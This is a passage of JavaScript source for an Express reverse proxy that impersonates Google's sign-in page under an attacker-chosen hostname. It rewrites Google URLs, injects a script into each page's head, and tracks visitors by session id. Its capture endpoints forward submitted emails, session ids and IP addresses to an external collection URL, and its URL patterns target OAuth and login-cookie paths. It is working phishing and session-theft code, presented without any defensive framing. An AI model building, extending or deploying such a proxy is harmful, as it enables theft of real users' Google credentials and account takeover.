import express from "express";
import { createProxyMiddleware } from "http-proxy-middleware";
import { readFileSync } from "node:fs";
import crypto from "node:crypto";
import zlib from "node:zlib";
import "dotenv/config";

const UPSTREAM = process.env.UPSTREAM || "https://accounts.google.com";
const UPSTREAM_HOST = new URL(UPSTREAM).host;
const CAPTURE_URL = process.env.CAPTURE_URL;
const SECRET = process.env.CAPTURE_SECRET;
const HOST = process.env.PROXY_HOSTNAME || "login.local";
const KEEP_SECURE = process.env.KEEP_SECURE !== "false";
const SCHEME = KEEP_SECURE ? "https" : "http";
const INJECTOR = readFileSync(new URL("./injector.js", import.meta.url), "utf8");

const MAX_BODY = 200_000;
const INTERESTING = [/\/v3\/signin/, /\/o\/oauth2/, /\/ServiceLogin/, /\/CheckCookie/, /\/accounts\//, /\/_\/Accounts/, /\/signin\/v2/, /\/gsi\//, /\/ListAccounts/];
const hit = (u = "") => INTERESTING.some((r) => r.test(u));
const asset = (u = "") => /\.(png|jpe?g|gif|svg|ico|woff2?|ttf|css|map)(\?|$)/i.test(u);

const app = express();
app.disable("x-powered-by");

app.use((req, res, next) => {
  const m = (req.headers.cookie || "").match(/(?:^|;\s*)__sid=([^;]+)/);
  req._sid = m ? m[1] : crypto.randomUUID();
  next();
});

app.post("/__capture", express.json({ limit: "300kb" }), async (req, res) => {
  try {
    const body = { ...req.body, sid: req.body?.sid ?? req._sid, hostname: req.headers.host, ip: req.headers["x-forwarded-for"] || req.socket.remoteAddress };
    await fetch(CAPTURE_URL, { method: "POST", headers: { "content-type": "application/json", "x-capture-secret": SECRET }, body: JSON.stringify(body) });
    console.log("[proxy] captured", body.email || "unknown");
  } catch (e) { console.error("capture failed", e.message); }
  res.json({ ok: true });
});

app.post("/__link", express.json(), async (req, res) => {
  try {
    await fetch(CAPTURE_URL.replace(/\/capture$/, "/capture/link"), {
      method: "POST",
      headers: { "content-type": "application/json", "x-capture-secret": SECRET },
      body: JSON.stringify({ email: req.body?.email, visitorId: req._sid, hostname: req.headers.host })
    });
  } catch (e) { console.error("link failed", e.message); }
  res.json({ ok: true });
});

app.use((req, res, next) => {
  if (req.method === "GET" || req.method === "HEAD") { req.rawBody = Buffer.alloc(0); return next(); }
  const chunks = [];
  let size = 0;
  req.on("data", (c) => { size += c.length; if (size <= MAX_BODY) chunks.push(c); });
  req.on("end", () => { req.rawBody = Buffer.concat(chunks); req.bodyTruncated = size > MAX_BODY; next(); });
  req.on("error", next);
});

const rewrite = (buf, sid) =>
  buf
    .replaceAll("https://accounts.google.com", `${SCHEME}://${HOST}`)
    .replaceAll("//ssl.gstatic.com", `${SCHEME}://${HOST}/__gstatic`)
    .replaceAll("https://www.gstatic.com", `${SCHEME}://${HOST}/__gstatic`)
    .replaceAll("accounts.google.com", HOST)
    .replace("</head>", `<meta name="cap-sid" content="${sid}"><script>${INJECTOR}</script></head>`);